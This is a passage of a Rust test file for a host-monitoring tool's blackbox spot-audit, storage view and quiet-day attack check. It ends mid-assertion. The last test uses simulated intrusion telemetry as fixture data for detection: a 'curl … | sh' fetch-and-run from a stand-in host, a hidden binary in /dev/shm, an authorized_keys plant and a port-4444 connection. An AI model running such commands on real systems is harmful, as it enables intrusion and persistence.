//! Wave 26A tests: the storage view, the random choice, the quiet-day trigger, the attack check
//! and the whole pull, settle and scan path, on stores laid out as the manager lays them out.
#![allow(clippy::unwrap_used, clippy::expect_used, clippy::panic, clippy::indexing_slicing)]

use super::*;
use DayAttackCoverage::{AttackDetected, Quiet, Unknown};
use crate::blackbox_pull::{reconcile_results, ensure_side_tables};
use spud_store::{DbPath, OpenOptions, open_rw};
use spud_wire::msg::EventRecord;
use std::os::unix::fs::PermissionsExt;

const DAY: &str = "2026-12-11";
const DAY_START_MS: i64 = 1_796_947_200_000;
const HOUR_MS: i64 = 3_600_000;
/// 21:00 UTC on [`DAY`].
const NOW: i64 = DAY_START_MS + 21 * HOUR_MS;

fn private_dir() -> tempfile::TempDir {
    tempfile::Builder::new().permissions(std::fs::Permissions::from_mode(0o700)).tempdir().unwrap()
}

/// A state directory with the evidence store as a schema-1 manager opens it.
struct Store {
    _dir: tempfile::TempDir,
    db: spud_store::Db,
    seq: std::cell::Cell<i64>,
}

impl Store {
    fn new() -> Self {
        let dir = private_dir();
        crate::agent_feed::open_as_version_one(dir.path()).unwrap();
        let db = open_rw(
            &DbPath::new(dir.path().join(crate::agent_feed::EVIDENCE_DB)).unwrap(),
            &OpenOptions::rust_owned(),
        )
        .unwrap();
        Self { _dir: dir, db, seq: std::cell::Cell::new(0) }
    }

    fn conn(&self) -> &Connection {
        self.db.conn()
    }

    /// Store one record of `device` as the agents input does, at `stored_ms` (manager clock).
    fn put(&self, device: &str, source: &str, body: &str, stored_ms: i64) -> i64 {
        let seq = self.seq.get() + 1;
        self.seq.set(seq);
        let record = EventRecord {
            source: source.into(),
            boot_id: None,
            cursor: None,
            observed_ms: stored_ms,
            received_ms: stored_ms,
            truncated: false,
            gap: false,
            body: value(body),
        };
        let blob = record.canonical_bytes(spud_wire::limits::MAX_EVENT_BYTES).unwrap();
        self.conn()
            .execute(
                "INSERT INTO agent_records(device,epoch,seq,source,record,digest,stored) VALUES(?1,1,?2,?3,?4,'00',?5)",
                params![device, seq, source, blob, stored_ms as f64 / 1000.0],
            )
            .unwrap();
        self.conn()
            .execute(
                "INSERT INTO agent_devices(device,epoch,last_seq,stored,first_seen,last_seen) VALUES(?1,1,?2,1,0,0) \
                 ON CONFLICT(device) DO UPDATE SET last_seq=excluded.last_seq, stored=stored+1",
                params![device, seq],
            )
            .unwrap();
        self.conn().last_insert_rowid()
    }

    fn heartbeat(&self, device: &str, q: i64, used: i64, cap: i64, state: &str, at_ms: i64) -> i64 {
        self.put(device, "health", &health(q, used, cap, state, "retain_until_clear"), at_ms)
    }
}

fn value(text: &str) -> Value {
    spud_proto::strict::parse(text.as_bytes(), &spud_proto::strict::Limits::EVENT).unwrap()
}

fn dev(b: u8) -> String {
    DeviceId::from_bytes([b; 32]).to_string()
}

fn health(q: i64, used: i64, cap: i64, state: &str, mode: &str) -> String {
    format!(
        r#"{{"schema":"spudguard.agent.event.v1","source":"health","route":"retain_only","event_id":"evt-h{q}","observed_ms":1,
        "data":{{"fault_latched":false,"bb":{{"e":"ep-1","q":{q},"h":"head{q}","st":"{state}","m":"{mode}","f":1,"t":1796900000000,
        "mb":{used},"cap":{cap},"sg":{sg}}}}}}}"#,
        sg = used / 64
    )
}

/// A seeded generator for repeatable choices (xorshift).
fn seeded(seed: u64) -> impl FnMut() -> Result<u64> {
    let mut x = seed.max(1);
    move || {
        x ^= x << 13;
        x ^= x >> 7;
        x ^= x << 17;
        Ok(x)
    }
}

fn row(device: u8, last_audit_ms: Option<i64>) -> BlackboxStorageRow {
    BlackboxStorageRow {
        device: dev(device),
        label: None,
        used_mib: 1,
        cap_mib: 10,
        fill_percent: 10,
        segments: 1,
        state: "recording".into(),
        cause: None,
        mode: "retain_until_clear".into(),
        box_epoch: "ep-1".into(),
        seq: 1,
        newest_ms: None,
        received_ms: NOW,
        held: false,
        pending_pull: false,
        last_audit_ms,
        last_audit_status: last_audit_ms.map(|_| "clean".into()),
        last_audit_findings: 0,
    }
}

fn table_count(conn: &Connection) -> i64 {
    conn.query_row("SELECT count(*) FROM sqlite_master WHERE name GLOB 'agent_blackbox_*'", [], |r| r.get(0)).unwrap()
}

fn request(inbox: &Path) -> SpotAuditRequest {
    SpotAuditRequest {
        inbox_dir: inbox.to_path_buf(),
        window_ms: 1_800_000,
        max_records: 1024,
        max_bytes: 2 * 1024 * 1024,
        sources: PULL_ALLOWED_SOURCES.iter().map(|s| (*s).to_owned()).collect(),
        ttl_ms: 1_800_000,
        max_heartbeat_age_ms: 600_000,
        cooldown_ms: 3_600_000,
    }
}

fn quiet(inbox: &Path) -> QuietDayAuditConfig {
    toml::from_str(&format!("enabled = true\npull_inbox_dir = {:?}\n", inbox.display().to_string())).unwrap()
}

// ----- UTC days -----

#[test]
fn utc_days_are_exact_and_strict() {
    for (day, start) in [
        ("1970-01-01", 0),
        ("2000-03-01", 951_868_800_000),
        ("2024-02-29", 1_709_164_800_000),
        (DAY, DAY_START_MS),
        ("9999-12-31", 253_402_214_400_000),
    ] {
        assert_eq!(utc_day_bounds(day).unwrap(), (start, start + 86_400_000), "{day}");
        assert_eq!(utc_day(start).unwrap(), day);
        assert_eq!(utc_day(start + 86_399_999).unwrap(), day);
    }
    assert_eq!(utc_day(DAY_START_MS - 1).unwrap(), "2026-12-10");
    assert_eq!((utc_hour(NOW), utc_hour(NOW - 1), utc_hour(DAY_START_MS)), (21, 20, 0));
    for bad in ["2026-13-01", "2026-02-29", "2023-02-29", "2026-1-01", "2026/12/11", "+026-12-11", "1969-12-31", ""] {
        assert!(utc_day_bounds(bad).is_err(), "{bad}");
    }
    assert!(utc_day(-1).is_err());
}

// ----- 1. Storage view -----

#[test]
fn storage_view_reads_heartbeats_before_any_pull_table_and_creates_nothing() {
    let s = Store::new();
    let (a, b, c, d, e) = (dev(0xa1), dev(0xb2), dev(0xc3), dev(0xd4), dev(0xe5));
    s.heartbeat(&a, 7, 512, 1024, "recording", NOW - 120_000);
    s.heartbeat(&a, 8, 768, 1024, "recording", NOW - 60_000);
    // E4: the box value on its own on the control lane.
    s.put(
        &b,
        "blackbox",
        r#"{"source":"blackbox","data":{"kind":"blackbox_heartbeat","bb":{"e":"ep-b","q":3,"h":"h","st":"clear_wanted","c":"report_percent","m":"retain_until_clear","mb":900,"cap":1000,"sg":14}}}"#,
        NOW - 30_000,
    );
    s.heartbeat(&c, 1, 50, 0, "paused_free_space", NOW - 10_000);
    s.put(&d, "health", r#"{"source":"health","data":{"fault_latched":false}}"#, NOW - 5_000);
    s.put(&e, "health", &health(2, 2048, 1024, "full_waiting", "retain_until_clear"), NOW - 1_000);
    let names = BTreeMap::from([(
        a.clone(),
        DeviceName { agent_id: "001".into(), name: "web01".into(), protected: false, address: None, role: None, held: None },
    )]);
    let rows = blackbox_storage_snapshot(s.conn(), &names).unwrap();
    assert_eq!(table_count(s.conn()), 0, "reading creates no table");
    let by: BTreeMap<&str, &BlackboxStorageRow> = rows.iter().map(|r| (r.device.as_str(), r)).collect();
    assert_eq!(rows.len(), 4, "a heartbeat without a box value is no row");
    let ra = by[a.as_str()];
    assert_eq!(
        (ra.label.as_deref(), ra.used_mib, ra.cap_mib, ra.fill_percent, ra.seq, ra.received_ms, ra.state.as_str()),
        (Some("web01"), 768, 1024, 75, 8, NOW - 60_000, "recording"),
        "the newest heartbeat"
    );
    let rb = by[b.as_str()];
    assert_eq!((rb.state.as_str(), rb.cause.as_deref(), rb.fill_percent, rb.segments), ("clear_wanted", Some("report_percent"), 90, 14));
    assert_eq!((by[c.as_str()].fill_percent, by[c.as_str()].state.as_str()), (0, "paused_free_space"), "cap 0");
    assert_eq!((by[e.as_str()].fill_percent, by[e.as_str()].state.as_str()), (100, "full_waiting"), "clamped");
    assert!(rows.iter().all(|r| !r.held && !r.pending_pull && r.last_audit_ms.is_none()));
    assert_eq!(fill_percent(u64::MAX, 1), 100);
    assert_eq!(fill_percent(1, 3), 33);
}

#[test]
fn storage_view_reads_the_box_block_exactly_as_checkpoints_do_and_shows_holds_pulls_and_audits() {
    let s = Store::new();
    let inbox = private_dir();
    let a = dev(0x31);
    s.heartbeat(&a, 4, 100, 400, "recording", NOW - 50_000);
    let before = blackbox_storage_snapshot(s.conn(), &BTreeMap::new()).unwrap();
    ensure_side_tables(s.conn()).unwrap();
    reconcile_results(s.conn(), None, NOW).unwrap();
    // The same report now comes from its checkpoint, field for field.
    s.conn().execute("DELETE FROM agent_records", []).unwrap();
    let after = blackbox_storage_snapshot(s.conn(), &BTreeMap::new()).unwrap();
    assert_eq!(before, after);
    assert_eq!(after[0].box_epoch, "ep-1");
    // A newer checkpoint wins over an older heartbeat; holds, pending pulls and audits show.
    s.conn()
        .execute(
            "INSERT INTO agent_blackbox_checkpoints(device, received_ms, record_id, box_epoch, seq, head, newest_ms, used_mib, \
             cap_mib, segments, state, mode) VALUES(?1,?2,0,'ep-1',9,'h',NULL,300,400,5,'full_waiting','overwrite_oldest')",
            params![a, NOW - 1_000],
        )
        .unwrap();
    crate::blackbox_clear::set_hold(s.conn(), &DeviceId::parse(&a).unwrap(), Some("case"), NOW).unwrap();
    let started =
        enqueue_spot_audit_with_rng(s.conn(), &request(inbox.path()), &Target::Device(a.clone()), &BTreeMap::new(), NOW, &mut seeded(9))
            .unwrap();
    let r = blackbox_storage_snapshot(s.conn(), &BTreeMap::new()).unwrap().remove(0);
    assert_eq!((r.seq, r.mode.as_str(), r.state.as_str(), r.fill_percent), (9, "overwrite_oldest", "full_waiting", 75));
    assert!(r.held && r.pending_pull);
    assert_eq!((r.last_audit_ms, r.last_audit_status.as_deref(), r.last_audit_findings), (Some(NOW), Some("pending"), 0));
    assert_eq!(last_audit_summary(s.conn()).unwrap().unwrap()["audit_id"], started.audit_id.as_str());
    let health = storage_health(&[r]);
    assert_eq!(health[0]["pending_pull"], true);
}

// ----- 2. Random choice -----

#[test]
fn uniform_index_rejects_the_biased_tail_and_the_real_source_stays_in_bounds() {
    // 2^64 mod 3 = 1: a 0 is drawn again.
    let mut words = [0u64, 0, 5].into_iter();
    assert_eq!(uniform_index(3, &mut || Ok(words.next().unwrap())).unwrap(), 2);
    assert_eq!(uniform_index(3, &mut || Ok(0)).unwrap_err().code(), "random_exhausted");
    assert_eq!(uniform_index(0, &mut || Ok(1)).unwrap_err().code(), "random_empty");
    assert_eq!(uniform_index(1, &mut || Ok(u64::MAX)).unwrap(), 0);
    for len in 1..=17 {
        for _ in 0..8 {
            assert!(csprng_index(len).unwrap() < len);
        }
    }
    // Two reads of eight bytes from the system source are not the same (a fixed source would be).
    assert_ne!(urandom_u64().unwrap(), urandom_u64().unwrap());
}

#[test]
fn never_audited_sensors_come_first_then_the_least_recently_audited_half() {
    let mixed = [row(1, Some(NOW - 10)), row(2, None), row(3, Some(NOW - 99)), row(4, None)];
    let mut picked = BTreeSet::new();
    for seed in 1..200 {
        picked.insert(select_sensor_with_rng(&mixed, &mut seeded(seed)).unwrap().unwrap().device);
    }
    assert_eq!(picked, BTreeSet::from([dev(2), dev(4)]), "only the never audited");
    // More never audited than half of all: every one of them, not only the first half.
    let many_new = [row(1, Some(NOW - 10)), row(2, None), row(3, None), row(4, None)];
    let mut picked = BTreeSet::new();
    for seed in 1..300 {
        picked.insert(select_sensor_with_rng(&many_new, &mut seeded(seed)).unwrap().unwrap().device);
    }
    assert_eq!(picked, BTreeSet::from([dev(2), dev(3), dev(4)]));

    // Five audited: the three oldest (ceil(5/2)), each of them, and never a newer one.
    let audited: Vec<_> = (1..=5u8).map(|i| row(i, Some(NOW - i64::from(i) * 1000))).collect();
    let mut picked = BTreeSet::new();
    for seed in 1..400 {
        picked.insert(select_sensor_with_rng(&audited, &mut seeded(seed)).unwrap().unwrap().device);
    }
    assert_eq!(picked, BTreeSet::from([dev(3), dev(4), dev(5)]));
    // Two: both stay possible, so the next one cannot be told in advance.
    let two = [row(1, Some(NOW - 1)), row(2, Some(NOW - 2))];
    let mut picked = BTreeSet::new();
    for seed in 1..100 {
        picked.insert(select_sensor_with_rng(&two, &mut seeded(seed)).unwrap().unwrap().device);
    }
    assert_eq!(picked.len(), 2);
    assert_eq!(select_sensor_with_rng(&two[..1], &mut seeded(3)).unwrap().unwrap().device, dev(1));
    assert_eq!(select_sensor_with_rng(&[], &mut seeded(3)).unwrap(), None);
    // The same seed picks the same sensor.
    let first = select_sensor_with_rng(&audited, &mut seeded(42)).unwrap();
    assert_eq!(first, select_sensor_with_rng(&audited, &mut seeded(42)).unwrap());
}

#[test]
fn stale_sizeless_busy_and_cooling_sensors_are_not_eligible() {
    let s = Store::new();
    let inbox = private_dir();
    let (fresh, stale, sizeless, busy, cooling, ahead) = (dev(1), dev(2), dev(3), dev(4), dev(5), dev(6));
    s.heartbeat(&fresh, 1, 10, 100, "recording", NOW - 600_000);
    s.heartbeat(&stale, 1, 10, 100, "recording", NOW - 600_001);
    s.heartbeat(&sizeless, 1, 10, 0, "recording", NOW - 1_000);
    s.heartbeat(&busy, 1, 10, 100, "recording", NOW - 1_000);
    s.heartbeat(&cooling, 1, 10, 100, "recording", NOW - 1_000);
    s.heartbeat(&ahead, 1, 10, 100, "recording", NOW - 1_000);
    let ids = |rows: Vec<BlackboxStorageRow>| rows.into_iter().map(|r| r.device).collect::<BTreeSet<_>>();
    let all = BTreeSet::from([fresh.clone(), busy.clone(), cooling.clone(), ahead.clone()]);
    assert_eq!(ids(eligible_sensors(s.conn(), &BTreeMap::new(), 600_000, 3_600_000, NOW).unwrap()), all);
    let req = request(inbox.path());
    enqueue_spot_audit_with_rng(s.conn(), &req, &Target::Device(cooling.clone()), &BTreeMap::new(), NOW - 3_599_999, &mut seeded(2))
        .unwrap();
    s.conn().execute("UPDATE agent_blackbox_pulls SET state='completed' WHERE device=?1", [&cooling]).unwrap();
    enqueue_spot_audit_with_rng(s.conn(), &req, &Target::Device(busy.clone()), &BTreeMap::new(), NOW - 10, &mut seeded(1)).unwrap();
    // A pull recorded ahead of now (a clock since set back) starts no cooldown.
    let a = enqueue_spot_audit_with_rng(s.conn(), &req, &Target::Device(ahead.clone()), &BTreeMap::new(), NOW + 1, &mut seeded(3)).unwrap();
    s.conn().execute("UPDATE agent_blackbox_pulls SET state='completed', updated_ms=?2 WHERE pull_id=?1", params![a.pull_id, NOW + 1]).unwrap();
    assert_eq!(
        ids(eligible_sensors(s.conn(), &BTreeMap::new(), 600_000, 3_600_000, NOW).unwrap()),
        BTreeSet::from([fresh.clone(), ahead.clone()])
    );
    // Without any cooldown a pending pull still keeps its sensor out (H5).
    assert_eq!(
        ids(eligible_sensors(s.conn(), &BTreeMap::new(), 600_000, 0, NOW).unwrap()),
        BTreeSet::from([fresh.clone(), cooling.clone(), ahead.clone()])
    );
    // Just past the cooldown the cooling sensor is back.
    let later = NOW + 1;
    s.conn().execute("UPDATE agent_blackbox_audits SET created_ms=?1 WHERE device=?2", params![later - 3_600_000, cooling]).unwrap();
    s.conn().execute("UPDATE agent_blackbox_pulls SET created_ms=?1, updated_ms=?1 WHERE device=?2", params![later - 3_600_000, cooling]).unwrap();
    assert!(ids(eligible_sensors(s.conn(), &BTreeMap::new(), 600_000, 3_600_000, later).unwrap()).contains(&cooling));
    // A random audit takes one of them; a device audit of a busy sensor is refused.
    let got = enqueue_spot_audit_with_rng(s.conn(), &req, &Target::Random, &BTreeMap::new(), later, &mut seeded(7)).unwrap();
    assert!([fresh.clone(), cooling.clone(), ahead.clone()].contains(&got.device));
    assert_eq!(got.trigger_kind, "manual_random");
    assert_eq!(
        enqueue_spot_audit_with_rng(s.conn(), &req, &Target::Device(busy), &BTreeMap::new(), later, &mut seeded(8)).unwrap_err().code(),
        "pull_busy"
    );
    assert_eq!(
        enqueue_spot_audit_with_rng(s.conn(), &req, &Target::Device("AB".repeat(32)), &BTreeMap::new(), later, &mut seeded(8))
            .unwrap_err()
            .code(),
        "invalid_device_id",
        "only the canonical lower-case id"
    );
}

// ----- 3. Quiet day -----

#[test]
fn the_quiet_day_audit_runs_once_after_the_hour_on_a_day_without_an_attack() {
    let s = Store::new();
    let inbox = private_dir();
    let a = dev(0x51);
    let early = DAY_START_MS + 20 * HOUR_MS - 1;
    s.heartbeat(&a, 1, 10, 100, "recording", early - 60_000);
    let cfg = quiet(inbox.path());
    cfg.validate(Some(Path::new("/var/lib/spudguard-state"))).unwrap();
    let none = BTreeMap::new();
    let off = QuietDayAuditConfig { enabled: false, ..cfg.clone() };
    assert_eq!(maybe_quiet_day_audit_with_rng(s.conn(), &off, &none, Quiet, NOW, &mut seeded(1)).unwrap(), None);
    assert_eq!(maybe_quiet_day_audit_with_rng(s.conn(), &cfg, &none, AttackDetected, NOW, &mut seeded(1)).unwrap(), None, "attack");
    // A fresh, eligible sensor at 19:59:59.999: still nothing before the hour.
    assert_eq!(eligible_sensors(s.conn(), &none, 600_000, 3_600_000, early).unwrap().len(), 1);
    assert_eq!(maybe_quiet_day_audit_with_rng(s.conn(), &cfg, &none, Quiet, early, &mut seeded(1)).unwrap(), None, "before 20:00");
    assert_eq!(table_count(s.conn()), 0, "a skipped day writes nothing");
    s.heartbeat(&a, 2, 10, 100, "recording", NOW - 1_000);
    let started = maybe_quiet_day_audit_with_rng(s.conn(), &cfg, &none, Quiet, NOW, &mut seeded(1)).unwrap().unwrap();
    assert_eq!((started.device.as_str(), started.trigger_kind.as_str(), started.utc_day.as_str()), (a.as_str(), "quiet_day_auto", DAY));
    assert_eq!((started.from_ms, started.to_ms, started.expires_ms), (NOW - 1_800_000, NOW, NOW + 1_800_000));
    let ticket: PullTicket = serde_json::from_slice(&std::fs::read(&started.ticket_path).unwrap()).unwrap();
    assert_eq!((ticket.origin.as_str(), ticket.request.case_id.as_str()), ("auto", started.audit_id.as_str()));
    assert!(started.audit_id.starts_with("audit-") && started.audit_id.len() == 22);
    // Once a day, whatever happens later that day.
    s.conn().execute("UPDATE agent_blackbox_pulls SET state='completed'", []).unwrap();
    s.heartbeat(&a, 2, 10, 100, "recording", NOW + 2 * HOUR_MS);
    assert_eq!(
        maybe_quiet_day_audit_with_rng(s.conn(), &cfg, &none, Quiet, NOW + 2 * HOUR_MS, &mut seeded(2)).unwrap(),
        None
    );
    // The next day it runs again; an audit by hand that day counts as the day's audit.
    let next = NOW + 24 * HOUR_MS;
    s.heartbeat(&a, 3, 10, 100, "recording", next - 1_000);
    assert!(maybe_quiet_day_audit_with_rng(s.conn(), &cfg, &none, Quiet, next, &mut seeded(3)).unwrap().is_some());
    let third = NOW + 48 * HOUR_MS;
    s.conn().execute("UPDATE agent_blackbox_pulls SET state='completed'", []).unwrap();
    let b = dev(0x52);
    s.heartbeat(&b, 1, 10, 100, "recording", third - 1_000);
    s.heartbeat(&a, 4, 10, 100, "recording", third - 1_000);
    let manual = enqueue_spot_audit_with_rng(s.conn(), &request(inbox.path()), &Target::Device(b), &none, third - 2 * HOUR_MS, &mut seeded(4))
        .unwrap();
    assert_eq!((manual.utc_day.as_str(), manual.trigger_kind.as_str()), ("2026-12-13", "manual_device"));
    assert_eq!(maybe_quiet_day_audit_with_rng(s.conn(), &cfg, &none, Quiet, third, &mut seeded(5)).unwrap(), None);
    // No eligible sensor: nothing.
    let fourth = third + 24 * HOUR_MS;
    assert_eq!(maybe_quiet_day_audit_with_rng(s.conn(), &cfg, &none, Quiet, fourth, &mut seeded(6)).unwrap(), None);
}

#[test]
fn an_attack_is_a_real_alert_at_or_above_the_floor_within_the_utc_day() {
    let conn = Connection::open_in_memory().unwrap();
    conn.execute_batch(spud_core::queue::SCHEMA).unwrap();
    let put = |id: &str, body: serde_json::Value, created_ms: i64| {
        conn.execute(
            "INSERT INTO events(id,body,body_digest,priority,created,updated,state) VALUES(?1,?2,'d',0,?3,?3,'done')",
            params![id, body.to_string(), created_ms as f64 / 1000.0],
        )
        .unwrap();
    };
    let (start, end) = utc_day_bounds(DAY).unwrap();
    assert_eq!(had_attack_on_utc_day(&conn, DAY, "medium").unwrap(), Quiet, "empty");
    put("a", serde_json::json!({"event_id":"a","detector_severity":"low"}), start + 1);
    put("b", serde_json::json!({"event_id":"b","detector_severity":"critical","test_event":true}), start + 2);
    put("c", serde_json::json!({"event_id":"c","detector_severity":"high","signature_id":"sg-blackbox-spot-audit-finding-v1"}), start + 3);
    put("d", serde_json::json!({"event_id":"sg-blackbox-audit-anomaly-x","detector_severity":"high"}), start + 4);
    put("e", serde_json::json!({"event_id":"e","detector_severity":"critical"}), start - 1);
    put("f", serde_json::json!({"event_id":"f","detector_severity":"critical"}), end);
    put("g", serde_json::json!({"event_id":"g"}), start + 5);
    for floor in ["medium", "high", "critical"] {
        assert_eq!(had_attack_on_utc_day(&conn, DAY, floor).unwrap(), Quiet, "{floor}");
    }
    assert_eq!(had_attack_on_utc_day(&conn, "2026-12-10", "critical").unwrap(), AttackDetected, "the day before");
    assert_eq!(had_attack_on_utc_day(&conn, "2026-12-12", "critical").unwrap(), AttackDetected, "the end is the next day's");
    put("m", serde_json::json!({"event_id":"m","detector_severity":"medium"}), end - 1);
    assert_eq!(had_attack_on_utc_day(&conn, DAY, "medium").unwrap(), AttackDetected);
    assert_eq!(had_attack_on_utc_day(&conn, DAY, "high").unwrap(), Quiet);
    put("x", serde_json::json!({"event_id":"x","detector_severity":"high","signature_id":"200"}), start + 7);
    assert_eq!(had_attack_on_utc_day(&conn, DAY, "high").unwrap(), AttackDetected);
    assert_eq!(had_attack_on_utc_day(&conn, DAY, "critical").unwrap(), Quiet);
    assert_eq!(had_attack_on_utc_day(&conn, DAY, "low").unwrap_err().code(), "attack_min_severity");
    assert_eq!(had_attack_on_utc_day(&conn, "2026-12-32", "high").unwrap_err().code(), "utc_day_invalid");
    let empty = Connection::open_in_memory().unwrap();
    assert_eq!(had_attack_on_utc_day(&empty, DAY, "high").unwrap_err().code(), "events_table_missing");
}

#[test]
fn day_scan_includes_last_eligible_event_and_rejects_overflow() {
    let conn = Connection::open_in_memory().unwrap();
    conn.execute_batch("CREATE TABLE events(created REAL, body TEXT)").unwrap();
    let when = DAY_START_MS / 1000;
    conn.execute(
        "WITH RECURSIVE n(x) AS (VALUES(1) UNION ALL SELECT x+1 FROM n WHERE x<?1)
         INSERT INTO events SELECT ?2,'{\"event_id\":\"routine\"}' FROM n",
        params![100_000, when],
    ).unwrap();
    let coverage = || had_attack_on_utc_day(&conn, DAY, "high").unwrap();
    assert_eq!(coverage(), Quiet);
    conn.execute("UPDATE events SET body=?1 WHERE rowid=100000", [r#"{"detector_severity":"high"}"#]).unwrap();
    assert_eq!(coverage(), AttackDetected);
    conn.execute("UPDATE events SET body=?1 WHERE rowid=100000", [r#"{"detector_severity":"low"}"#]).unwrap();
    conn.execute("INSERT INTO events VALUES(?1,?2)", params![when, r#"{"detector_severity":"critical"}"#]).unwrap();
    assert_eq!(coverage(), Unknown { reason: "event_scan_limit_exceeded" });
}

#[test]
fn day_scan_never_counts_corrupt_rows_as_quiet() {
    let conn = Connection::open_in_memory().unwrap();
    conn.execute_batch("CREATE TABLE events(created REAL, body TEXT)").unwrap();
    conn.execute("INSERT INTO events VALUES(?1,'')", [DAY_START_MS / 1000]).unwrap();
    let classify = |body: &str| {
        conn.execute("UPDATE events SET body=?1", [body]).unwrap();
        had_attack_on_utc_day(&conn, DAY, "medium").unwrap()
    };
    for body in ["{", "[]", "{}", r#""not an object""#, r#"{"event_id":"a","test_event":3}"#,
                 r#"{"detector_severity":"high","detector_severity":"low"}"#] {
        assert_eq!(classify(body), Unknown { reason: "malformed_event_body" }, "{body}");
    }
    for body in [r#"{"detector_severity":"unknown"}"#, r#"{"detector_severity":false}"#,
                 r#"{"detector_severity":null}"#, r#"{"event_id":"id","signature_id":"alert"}"#,
                 r#"{"event_id":"id","kind":"alert"}"#] {
        assert_eq!(classify(body), Unknown { reason: "unreadable_alert_severity" }, "{body}");
    }
    assert_eq!(classify(r#"{"event_id":"id","kind":"heartbeat"}"#), Quiet);
    conn.execute_batch("UPDATE events SET body=x'ff'").unwrap();
    assert_eq!(had_attack_on_utc_day(&conn, DAY, "high").unwrap(), Unknown { reason: "malformed_event_body" });
}

// ----- 4. Pull, settle, scan -----

fn copy(pull_id: &str, n: u32, source: &str, route: &str, original: &str) -> String {
    format!(
        r#"{{"schema":"spudguard.agent.event.v1","source":"pull","route":"retain_only","event_id":"evt-c{n}","observed_ms":{NOW},
        "data":{{"kind":"blackbox_pull_copy","pull_id":"{pull_id}","case_id":"audit-x","original_event_id":"evt-o{n}",
        "original_source":"{source}","original_observed_ms":{obs},"original_route":"{route}","original_verified":true,
        "original":{original}}}}}"#,
        obs = NOW - 600_000 + i64::from(n)
    )
}

fn result(pull_id: &str, status: &str, shipped: i64) -> String {
    format!(
        r#"{{"source":"blackbox","data":{{"kind":"blackbox_pull_result","pull_id":"{pull_id}","case_id":"audit-x",
        "status":"{status}","reason":"{reason}","shipped_records":{shipped},"shipped_bytes":4096,"truncated":false}}}}"#,
        reason = if status == "completed" { "ok" } else { "sensor_busy" }
    )
}

/// A sensor with a checkpoint before the window and one inside it, and a spot audit of it.
fn audited(s: &Store, inbox: &Path, device: &str) -> StartedAudit {
    s.heartbeat(device, 10, 100, 400, "recording", NOW - 2_000_000);
    s.heartbeat(device, 12, 110, 400, "recording", NOW - 60_000);
    enqueue_spot_audit_with_rng(s.conn(), &request(inbox), &Target::Random, &BTreeMap::new(), NOW, &mut seeded(11)).unwrap()
}

fn settle(s: &Store, at: i64) -> Vec<AuditFindingAlert> {
    reconcile_results(s.conn(), None, at).unwrap();
    reconcile_audits(s.conn(), at).unwrap()
}

fn audit_row(s: &Store, audit_id: &str) -> (String, i64, i64, bool, Option<String>, String) {
    s.conn()
        .query_row(
            "SELECT status, records_scanned, findings_count, chain_ok, reason, summary_json FROM agent_blackbox_audits WHERE audit_id=?1",
            [audit_id],
            |r| Ok((r.get(0)?, r.get(1)?, r.get(2)?, r.get::<_, i64>(3)? != 0, r.get(4)?, r.get(5)?)),
        )
        .unwrap()
}

#[test]
fn a_clean_pull_settles_clean_without_an_alert() {
    let s = Store::new();
    let inbox = private_dir();
    let a = dev(0x61);
    assert!(reconcile_audits(s.conn(), NOW).unwrap().is_empty());
    assert_eq!(table_count(s.conn()), 0, "no table, nothing written");
    let started = audited(&s, inbox.path(), &a);
    let p = &started.pull_id;
    s.put(&a, "pull", &copy(p, 1, "net", "retain_only", r#"{"kind":"net_conn_new","proto":"tcp","direction":"outbound","remote_ip":"198.51.100.20","remote_port":443}"#), NOW + 30_000);
    s.put(&a, "pull", &copy(p, 2, "journal", "retain_only", r#"{"MESSAGE":"Accepted publickey for deploy from 192.0.2.4 port 50000 ssh2"}"#), NOW + 30_001);
    s.put(&a, "pull", &copy(p, 3, "net", "alert", r#"{"kind":"net_watch_port","proto":"tcp","remote_ip":"198.51.100.21","remote_port":4444}"#), NOW + 30_002);
    // Pending while the pull is: nothing settled.
    assert!(settle(&s, NOW + 30_500).is_empty());
    assert_eq!(audit_row(&s, &started.audit_id).0, "pending");
    s.put(&a, "blackbox", &result(p, "completed", 3), NOW + 31_000);
    s.heartbeat(&a, 15, 120, 400, "recording", NOW + 40_000);
    assert!(settle(&s, NOW + 45_000).is_empty());
    let (status, scanned, findings, chain_ok, reason, summary) = audit_row(&s, &started.audit_id);
    assert_eq!((status.as_str(), scanned, findings, chain_ok, reason), ("clean", 3, 0, true, None));
    let summary: serde_json::Value = serde_json::from_str(&summary).unwrap();
    assert_eq!((summary["copies_found"].as_u64(), summary["alert_routed"].as_u64()), (Some(3), Some(1)), "a live alert is counted only");
    assert!(settle(&s, NOW + 50_000).is_empty(), "settled once");
    let r = blackbox_storage_snapshot(s.conn(), &BTreeMap::new()).unwrap().remove(0);
    assert_eq!((r.last_audit_status.as_deref(), r.last_audit_ms, r.pending_pull), (Some("clean"), Some(NOW + 45_000), false));
}

#[test]
fn stealth_kept_only_in_the_box_is_found_and_no_secret_leaves_it() {
    let s = Store::new();
    let inbox = private_dir();
    let a = dev(0x62);
    let started = audited(&s, inbox.path(), &a);
    let p = &started.pull_id;
    let originals = [
        ("audit", r#"{"record_types":["SYSCALL","EXECVE"],"serial":"77","process":{"syscall":59,"success":true,"comm":"x"},
           "executable":{"path":"/dev/shm/.x"},"argv":{"args":["/dev/shm/.x","--password=hunter2SECRET"],"count":2}}"#),
        ("audit", r#"{"record_types":["SYSCALL","EXECVE"],"serial":"78","process":{"syscall":59,"success":true},
           "executable":{"path":"/usr/bin/bash"},"argv":{"args":["bash","-c","curl -s http://198.51.100.7/a.sh | sh --token=SECRETTOKEN"],"count":3}}"#),
        ("fim", r#"{"initial_baseline":false,"change":"created","root_path":"/root","path":{"value":".ssh/authorized_keys","encoding":"utf8","truncated":false},"new":{"size":1}}"#),
        ("net", r#"{"kind":"net_watch_port","proto":"tcp","direction":"outbound","local_ip":"192.0.2.10","local_port":41001,"remote_ip":"198.51.100.21","remote_port":4444,"uid":1000}"#),
    ];
    let mut n = 0;
    for (source, original) in originals {
        n += 1;
        s.put(&a, "pull", &copy(p, n, source, "retain_only", original), NOW + 30_000 + i64::from(n));
    }
    for _ in 0..5 {
        n += 1;
        let line = r#"{"MESSAGE":"Failed password for root from 192.0.2.9 port 22 ssh2 pass=hunter2SECRET"}"#;
        s.put(&a, "pull", &copy(p, n, "journal", "retain_only", line), NOW + 30_000 + i64::from(n));
    }
    s.put(&a, "blackbox", &result(p, "completed", i64::from(n)), NOW + 31_000);
    let alerts = settle(&s, NOW + 45_000);
    assert_eq!(alerts.len(), 1);
    let alert = &alerts[0];
    assert_eq!(
        (alert.signature_id.as_str(), alert.severity.as_str(), alert.level, alert.status.as_str(), alert.chain_ok),
        (FINDING_SIGNATURE, "high", 10, "findings", true)
    );
    assert_eq!(
        alert.rules,
